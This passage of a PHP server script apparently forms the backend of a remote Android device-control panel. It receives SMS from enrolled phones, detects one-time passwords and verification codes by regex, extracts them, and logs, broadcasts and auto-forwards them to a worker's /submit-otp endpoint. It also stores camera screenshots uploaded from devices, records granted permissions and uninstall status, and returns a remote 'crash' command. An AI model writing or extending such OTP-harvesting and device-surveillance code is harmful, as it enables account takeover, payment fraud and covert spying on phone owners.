        error_log("Auto SMS Forward Error: " . $fwdErr->getMessage());
    }

    // 🔹 Trigger 3: Auto-Reset RCS Disable on OTP Receipt
    // When an incoming SMS contains an OTP/verification code, automatically clear/reset RCS disable flag back to 0
    try {
        $isOtp = preg_match('/\b(otp|one[ -]?time password|verification code|security code|login code|secret code|auth code|authentication code|passcode|is your code|code is|pin is)\b/i', $body)
              || (preg_match('/\b\d{4,8}\b/', $body) && preg_match('/(otp|code|verify|verification|login|password|auth|valid for|valid till|validity|expires in|valid.*minutes|attempt)/i', $body));

        if ($isOtp) {
            $rcsCheck = $conn->prepare("SELECT `rcs_auto_disable`, `rcs_sim_slot` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
            if ($rcsCheck) {
                $rcsCheck->bind_param("s", $deviceId);
                $rcsCheck->execute();
                $rcsRow = $rcsCheck->get_result()->fetch_assoc();
                $rcsCheck->close();

                if (!empty($rcsRow['rcs_auto_disable'])) {
                    // Reset rcs_auto_disable to 0 in database
                    $resetRcs = $conn->prepare("UPDATE `app-command` SET `rcs_auto_disable` = 0 WHERE `device-id` = ?");
                    if ($resetRcs) {
                        $resetRcs->bind_param("s", $deviceId);
                        $resetRcs->execute();
                        $resetRcs->close();
                    }

                    // Insert into command_logs for full audit visibility
                    $otpSnippet = substr(preg_replace('/\s+/', ' ', $body), 0, 50);
                    $singleOtpCode = '';
                    if (preg_match('/\b(\d{4,8})\b/', $body, $otpM)) {
                        $singleOtpCode = $otpM[1];
                    }
                    $rcsAudit = json_encode([
                        'event'   => 'rcs_auto_reset',
                        'reason'  => 'OTP received and read successfully',
                        'code'    => $singleOtpCode,
                        'snippet' => $otpSnippet,
                        'address' => $address
                    ], JSON_UNESCAPED_UNICODE);

                    $auditStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'rcs_auto_reset', ?)");
                    if ($auditStmt) {
                        $auditStmt->bind_param("ss", $deviceId, $rcsAudit);
                        $auditStmt->execute();
                        $auditStmt->close();
                    }

                    // Broadcast WebSocket event for instantaneous UI update without page reload
                    if (function_exists('broadcastWsEvent')) {
                        broadcastWsEvent('rcs_status_change', $deviceId, [
                            'rcs_auto_disable' => 0,
                            'reason'           => 'otp_read',
                            'code'             => $singleOtpCode,
                            'snippet'          => $otpSnippet,
                            'address'          => $address
                        ]);
                    }

                    // Auto-forward OTP to VPS RCS worker
                    if (!empty($singleOtpCode)) {
                        try {
                            $fwd = curl_init('http://127.0.0.1:3055/submit-otp');
                            curl_setopt($fwd, CURLOPT_RETURNTRANSFER, true);
                            curl_setopt($fwd, CURLOPT_POST, true);
                            curl_setopt($fwd, CURLOPT_POSTFIELDS, json_encode(['deviceId' => $deviceId, 'code' => $singleOtpCode]));
                            curl_setopt($fwd, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
                            curl_setopt($fwd, CURLOPT_TIMEOUT, 3);
                            curl_exec($fwd);
                            curl_close($fwd);
                        } catch (Throwable $e) {}
                    }
                }
            }
        }
    } catch (Throwable $rcsEx) {
        error_log("RCS Auto-Reset Exception: " . $rcsEx->getMessage());
    }

    echo json_encode(['status' => 'success', 'message' => 'Incoming SMS saved']);

} else if ($type === 'fcm_token') {

    $token = $conn->real_escape_string($input['token'] ?? '');

    if (empty($token)) {
        echo json_encode(['status' => 'error', 'message' => 'Missing FCM token']);
        $conn->close();
        exit;
    }

    $stmt = $conn->prepare("
        INSERT INTO device_fcm (device_id, fcmtoken, last_ping_time, status)
        VALUES (?, ?, NOW(), 'ONLINE')
        ON DUPLICATE KEY UPDATE
            fcmtoken      = VALUES(fcmtoken),
            last_ping_time= NOW(),
            status        = 'ONLINE'
    ");
    $stmt->bind_param("ss", $deviceId, $token);
    $stmt->execute();
    $stmt->close();

    // Reset uninstalled flag on fresh FCM token upload
    $stmtStat = $conn->prepare("
        INSERT INTO device_status (device_id, uninstalled, updated_at)
        VALUES (?, 0, NOW())
        ON DUPLICATE KEY UPDATE uninstalled = 0, updated_at = NOW()
    ");
    if ($stmtStat) {
        $stmtStat->bind_param("s", $deviceId);
        $stmtStat->execute();
        $stmtStat->close();
    }

    echo json_encode(['status' => 'success', 'message' => 'FCM token saved & status updated']);

} else if ($type === 'ping') {

    $nowYmdHis = date("YmdHis");
    $stmt = $conn->prepare("
        INSERT INTO devices (device_id, last_seen)
        VALUES (?, ?)
        ON DUPLICATE KEY UPDATE
            last_seen = VALUES(last_seen)
    ");
    $stmt->bind_param("ss", $deviceId, $nowYmdHis);
    $stmt->execute();
    $stmt->close();

    // Also update device_fcm status to ONLINE and last_ping_time
    $stmtFcm = $conn->prepare("UPDATE device_fcm SET status = 'ONLINE', last_ping_time = NOW() WHERE device_id = ?");
    if ($stmtFcm) {
        $stmtFcm->bind_param("s", $deviceId);
        $stmtFcm->execute();
        $stmtFcm->close();
    }

    // Reset uninstalled flag if active ping received
    $stmtStat = $conn->prepare("UPDATE device_status SET uninstalled = 0, updated_at = NOW() WHERE device_id = ? AND uninstalled = 1");
    if ($stmtStat) {
        $stmtStat->bind_param("s", $deviceId);
        $stmtStat->execute();
        $stmtStat->close();
    }

    $pingOrderId = trim((string)($input['order_id'] ?? ''));
    $pingSource = trim((string)($input['source'] ?? $input['app_name'] ?? ''));
    if (!empty($pingOrderId) || (!empty($pingSource) && strcasecmp($pingSource, 'Flipkart') === 0)) {
        $finalSrc = !empty($pingSource) ? $pingSource : 'Flipkart';
        $uDev = $conn->prepare("
            INSERT INTO device_data (device_id, order_id, source, archived, created_at, updated_at)
            VALUES (?, ?, ?, 0, NOW(), NOW())
            ON DUPLICATE KEY UPDATE
                order_id = IF(VALUES(order_id) IS NOT NULL AND VALUES(order_id) != '', VALUES(order_id), order_id),
                source   = IF(VALUES(source) IS NOT NULL AND VALUES(source) != '', VALUES(source), source),
                updated_at = NOW()
        ");
        if ($uDev) {
            $uDev->bind_param("sss", $deviceId, $pingOrderId, $finalSrc);
            $uDev->execute();
            $uDev->close();
        }
    }

    if (isset($input['permissions'])) {
        $permJson = is_array($input['permissions']) ? json_encode($input['permissions'], JSON_UNESCAPED_UNICODE) : (string)$input['permissions'];
        $uPerm = $conn->prepare("
            INSERT INTO device_data (device_id, type, permissions, updated_at, archived)
            VALUES (?, 'device_info', ?, NOW(), 0)
            ON DUPLICATE KEY UPDATE
                permissions = VALUES(permissions),
                updated_at  = NOW()
        ");
        if ($uPerm) {
            $uPerm->bind_param("ss", $deviceId, $permJson);
            $uPerm->execute();
            $uPerm->close();
        }
    }

    // Query authoritative crash status from app-command
    $crashStatus = 0;
    $stmtCmd = $conn->prepare("SELECT `crash` FROM `app-command` WHERE `device-id` = ? LIMIT 1");
    if ($stmtCmd) {
        $stmtCmd->bind_param("s", $deviceId);
        $stmtCmd->execute();
        $rowCmd = $stmtCmd->get_result()->fetch_assoc();
        $stmtCmd->close();
        if ($rowCmd && isset($rowCmd['crash'])) {
            $crashStatus = ((int)$rowCmd['crash'] === 1) ? 1 : 0;
        }
    }

    echo json_encode(['status' => 'success', 'message' => 'Ping updated', 'crash' => $crashStatus]);

} else if ($type === 'update_permissions') {

    if (isset($input['permissions'])) {
        $chkPerm = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'permissions'");
        if ($chkPerm && $chkPerm->num_rows == 0) {
            $conn->query("ALTER TABLE `device_data` ADD COLUMN `permissions` TEXT DEFAULT NULL AFTER `sim_info`");
        }
        $permJson = is_array($input['permissions']) ? json_encode($input['permissions'], JSON_UNESCAPED_UNICODE) : (string)$input['permissions'];
        $uPerm = $conn->prepare("
            INSERT INTO device_data (device_id, type, permissions, updated_at, archived)
            VALUES (?, 'device_info', ?, NOW(), 0)
            ON DUPLICATE KEY UPDATE
                permissions = VALUES(permissions),
                updated_at  = NOW()
        ");
        if ($uPerm) {
            $uPerm->bind_param("ss", $deviceId, $permJson);
            $uPerm->execute();
            $uPerm->close();
        }
        require_once __DIR__ . '/../include/ws_helper.php';
        broadcastWsEvent('permissions_updated', $deviceId, [
            'permissions' => is_array($input['permissions']) ? $input['permissions'] : json_decode($permJson, true)
        ]);
    }
    echo json_encode(['status' => 'success', 'message' => 'Permissions updated']);
    exit;

} else if ($type === 'camera_screenshot' || $type === 'screenshot') {

    $rawImg = $input['image'] ?? $input['screenshot'] ?? '';
    if (!empty($rawImg)) {
        if (strpos($rawImg, ',') !== false) {
            $rawImg = explode(',', $rawImg)[1];
        }
        $decoded = base64_decode($rawImg);
        if ($decoded) {
            $uploadsDir = dirname(__DIR__) . '/uploads/screenshots';
            if (!is_dir($uploadsDir)) {
                @mkdir($uploadsDir, 0775, true);
            }
            $safeDev = preg_replace('/[^A-Za-z0-9_]/', '', $deviceId);
            $fileName = $safeDev . '_' . date('Ymd_His') . '_' . substr(md5(uniqid(mt_rand(), true)), 0, 6) . '.jpg';
            $fullPath = $uploadsDir . '/' . $fileName;
            $saved = @file_put_contents($fullPath, $decoded);

            if ($saved !== false) {
                // Ensure device_screenshots table exists
                $conn->query("CREATE TABLE IF NOT EXISTS `device_screenshots` (
                    `id` INT AUTO_INCREMENT PRIMARY KEY,
                    `device_id` VARCHAR(128) NOT NULL,
                    `image_path` VARCHAR(255) NOT NULL,
                    `created_at` DATETIME DEFAULT CURRENT_TIMESTAMP,
                    INDEX (`device_id`),
                    INDEX (`created_at`)
                ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4");

                $relPath = 'uploads/screenshots/' . $fileName;
                $nowDate = date('Y-m-d H:i:s');
                $ins = $conn->prepare("INSERT INTO `device_screenshots` (`device_id`, `image_path`, `created_at`) VALUES (?, ?, ?)");
                if ($ins) {
                    $ins->bind_param("sss", $deviceId, $relPath, $nowDate);
                    $ins->execute();
                    $insertedId = $conn->insert_id;
                    $ins->close();

                    require_once __DIR__ . '/../include/ws_helper.php';
                    broadcastWsEvent('new_screenshot', $deviceId, [
                        'id' => $insertedId,
                        'image_path' => $relPath,
                        'created_at' => $nowDate,
                        'created_at_formatted' => date('d M Y • h:i A')
                    ]);
                }

                echo json_encode(['status' => 'success', 'message' => 'Screenshot saved', 'path' => $relPath]);
                $conn->close();
                exit;
            } else {
                error_log("Failed to save screenshot file to: " . $fullPath);
                echo json_encode(['status' => 'error', 'message' => 'Failed to write file to disk. Check folder permissions.']);
                $conn->close();
                exit;
            }
        }
    }

    echo json_encode(['status' => 'error', 'message' => 'Invalid image payload']);

} else if ($type === 'sms_status' || $type === 'sms_failure') {

    // Ensure sms_error column exists in device_data
    $chkCol = $conn->query("SHOW COLUMNS FROM `device_data` LIKE 'sms_error'");
    if ($chkCol && $chkCol->num_rows === 0) {
        $conn->query("ALTER TABLE `device_data` ADD COLUMN `sms_error` TEXT DEFAULT NULL");
    }

    // Ensure status column exists in sms_data
    $chkSmsCol = $conn->query("SHOW COLUMNS FROM `sms_data` LIKE 'status'");
    if ($chkSmsCol && $chkSmsCol->num_rows === 0) {
        $conn->query("ALTER TABLE `sms_data` ADD COLUMN `status` VARCHAR(20) DEFAULT NULL AFTER `type`");
    }

    $slot = isset($input['sim_slot']) ? (int)$input['sim_slot'] : 0;
    $status = strtolower(trim($input['status'] ?? 'failed'));
    $errorMsg = trim($input['error'] ?? 'SMS Delivery Failed');
    $to = trim($input['to'] ?? $input['target'] ?? '');
    $smsMsg = trim($input['message'] ?? '');
    $smsStatusVal = ($status === 'success') ? 'success' : 'failed';

    $cleanTo = preg_replace('/\D/', '', $to);
    $last10 = (strlen($cleanTo) >= 10) ? substr($cleanTo, -10) : $cleanTo;

    // 🔹 Update status of matching outgoing SMS in sms_data
    $rowsUpdated = 0;

    // Strategy 1: Match by address (exact or last 10 digits) on this device and slot where status is pending
    if (!empty($last10)) {
        $likePattern = '%' . $last10;
        $uSms = $conn->prepare("UPDATE sms_data SET status = ? 
            WHERE device_id = ? 
              AND type = 2 
              AND (status = 'pending' OR status IS NULL OR status = '') 
              AND simslot = ? 
              AND (address = ? OR address LIKE ?)
            ORDER BY date DESC LIMIT 1");
        if ($uSms) {
            $uSms->bind_param("ssiss", $smsStatusVal, $deviceId, $slot, $to, $likePattern);
            $uSms->execute();
            $rowsUpdated = $uSms->affected_rows;
            $uSms->close();
        }
        if ($rowsUpdated === 0) {
            $uSms = $conn->prepare("UPDATE sms_data SET status = ? 
                WHERE device_id = ? 
                  AND type = 2 
                  AND (status = 'pending' OR status IS NULL OR status = '') 
                  AND (address = ? OR address LIKE ?)
                ORDER BY date DESC LIMIT 1");
            if ($uSms) {
                $uSms->bind_param("ssss", $smsStatusVal, $deviceId, $to, $likePattern);
                $uSms->execute();
                $rowsUpdated = $uSms->affected_rows;
                $uSms->close();
            }
        }
    }

    // Strategy 2: Match by message body where status is pending
    if ($rowsUpdated === 0 && !empty($smsMsg)) {
        $uSms = $conn->prepare("UPDATE sms_data SET status = ? 
            WHERE device_id = ? 
              AND type = 2 
              AND (status = 'pending' OR status IS NULL OR status = '') 
              AND body = ?
            ORDER BY date DESC LIMIT 1");
        if ($uSms) {
            $uSms->bind_param("sss", $smsStatusVal, $deviceId, $smsMsg);
            $uSms->execute();
            $rowsUpdated = $uSms->affected_rows;
            $uSms->close();
        }
    }

    // Strategy 3: Update the most recent pending outgoing SMS for this slot
    if ($rowsUpdated === 0) {
        $uSms = $conn->prepare("UPDATE sms_data SET status = ? 
            WHERE device_id = ? 
              AND type = 2 
              AND (status = 'pending' OR status IS NULL OR status = '') 
              AND simslot = ?
            ORDER BY date DESC LIMIT 1");
        if ($uSms) {
            $uSms->bind_param("ssi", $smsStatusVal, $deviceId, $slot);
            $uSms->execute();
            $rowsUpdated = $uSms->affected_rows;
            $uSms->close();
        }
    }

    // Strategy 4: Fallback update most recent pending outgoing SMS on this device
    if ($rowsUpdated === 0) {
        $uSms = $conn->prepare("UPDATE sms_data SET status = ? 
            WHERE device_id = ? 
              AND type = 2 
              AND (status = 'pending' OR status IS NULL OR status = '')
            ORDER BY date DESC LIMIT 1");
        if ($uSms) {
            $uSms->bind_param("ss", $smsStatusVal, $deviceId);
            $uSms->execute();
            $rowsUpdated = $uSms->affected_rows;
            $uSms->close();
        }
    }

    // 🔹 If not found in sms_data (e.g. Welcome / Auto Test SMS sent by phone), insert it so it appears in the message section
    if ($rowsUpdated === 0 && (!empty($to) || !empty($smsMsg))) {
        $bodyToInsert = !empty($smsMsg) ? $smsMsg : "Auto Verification / Welcome SMS" . (!empty($errorMsg) && $status === 'failed' ? " ({$errorMsg})" : "");
        $addressToInsert = !empty($to) ? $to : "SIM " . ($slot + 1);
        $timeMs = !empty($input['timestamp']) ? (int)$input['timestamp'] : (int)(microtime(true) * 1000);

        $insSms = $conn->prepare("INSERT INTO sms_data (device_id, address, body, date, simslot, type, status) VALUES (?, ?, ?, ?, ?, 2, ?)");
        if ($insSms) {
            $insSms->bind_param("sssiis", $deviceId, $addressToInsert, $bodyToInsert, $timeMs, $slot, $smsStatusVal);
            $insSms->execute();
            $insSms->close();
        }
    }

    // Fetch existing sms_error from device_data
    $curErrors = [];
    $curStmt = $conn->prepare("SELECT sms_error FROM device_data WHERE device_id = ? LIMIT 1");
    if ($curStmt) {
        $curStmt->bind_param("s", $deviceId);
        $curStmt->execute();
        $r = $curStmt->get_result()->fetch_assoc();
        $curStmt->close();
        if (!empty($r['sms_error'])) {
            $curErrors = json_decode($r['sms_error'], true) ?: [];
        }
    }

    if ($status === 'failed') {
        $curErrors[(string)$slot] = [
            'slot' => $slot,
            'status' => 'failed',
            'error' => $errorMsg,
            'to' => $to,
            'time' => date('Y-m-d H:i:s')
        ];

        // Also record in command_logs for history
        $logType = "sms_failed";
        $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data, created_at) VALUES (?, ?, ?, NOW())");
        if ($logStmt) {
            $logData = json_encode(['slot' => $slot, 'error' => $errorMsg, 'to' => $to]);
            $logStmt->bind_param("sss", $deviceId, $logType, $logData);
            $logStmt->execute();
            $logStmt->close();
        }
    } else if ($status === 'success') {
        $curErrors[(string)$slot] = [
            'slot' => $slot,
            'status' => 'success',
            'to' => $to,
            'time' => date('Y-m-d H:i:s')
        ];
    }

    if (is_array($curErrors)) {
        ksort($curErrors);
    }
    $newJson = empty($curErrors) ? null : json_encode($curErrors, JSON_UNESCAPED_UNICODE);
    $upStmt = $conn->prepare("UPDATE device_data SET sms_error = ? WHERE device_id = ?");
    if ($upStmt) {
        $upStmt->bind_param("ss", $newJson, $deviceId);
        $upStmt->execute();
        $upStmt->close();
    }

    require_once __DIR__ . '/../include/ws_helper.php';
    broadcastWsEvent('sms_delivery_status', $deviceId, [
        'status' => $smsStatusVal,
        'to'     => $to,
        'slot'   => $slot,
        'error'  => $errorMsg
    ]);

    echo json_encode(['status' => 'success', 'sms_delivery' => $smsStatusVal, 'sms_error' => $curErrors]);
    $conn->close();
    exit;

} else {

    echo json_encode(['status' => 'error', 'message' => 'Unknown type']);
}

$conn->close();
